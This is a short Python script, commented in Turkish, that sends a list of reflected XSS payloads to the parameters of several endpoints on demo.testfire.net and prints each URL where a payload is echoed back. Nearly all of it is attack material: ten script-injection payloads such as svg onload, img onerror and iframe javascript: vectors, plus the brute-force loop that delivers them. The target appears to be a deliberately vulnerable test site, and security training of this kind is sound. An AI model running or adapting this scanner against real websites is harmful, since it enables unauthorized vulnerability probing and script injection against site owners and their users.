import urllib.request, urllib.parse, itertools, sys, socket

BASE = "http://demo.testfire.net"
TIMEOUT = 8
socket.setdefaulttimeout(TIMEOUT)

# Reflected XSS icin yansima cikmayan parametreler (onceki 45 denemeden)
PARAMS = ["q", "search", "name", "id", "user", "msg", "comment", "redirect", "url", "input", "query", "s"]
ENDPOINTS = ["/search.jsp", "/index.jsp", "/login.jsp", "/comment.jsp", "/sendFeedback"]

PAYLOADS = [
    '"><svg/onload=alert(1)>',
    "'><img src=x onerror=alert(1)>",
    '"><script>alert(1)</script>',
    'javascript:alert(1)',
    '"><iframe src=javascript:alert(1)>',
    '"><body onload=alert(1)>',
    '"><details open ontoggle=alert(1)>',
    '%22%3E%3Csvg%2Fonload%3Dalert(1)%3E',
    '\\"><svg/onload=alert(1)>',
    '"><a href="javascript:alert(1)">x</a>',
]

def test(url):
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            body = r.read(4096).decode("utf-8", "ignore")
            return body
    except Exception as e:
        return ""

hits = 0
total = 0
for ep, p, pl in itertools.product(ENDPOINTS, PARAMS, PAYLOADS):
    total += 1
    url = BASE + ep + "?" + p + "=" + urllib.parse.quote(pl, safe="")
    body = test(url)
    marker = pl.split("alert(1)")[0][:15]
    if "alert(1)" in body or (marker and marker in body):
        print("[REFLECT] " + url)
        hits += 1

print("Toplam: %d, Yansima: %d" % (total, hits))
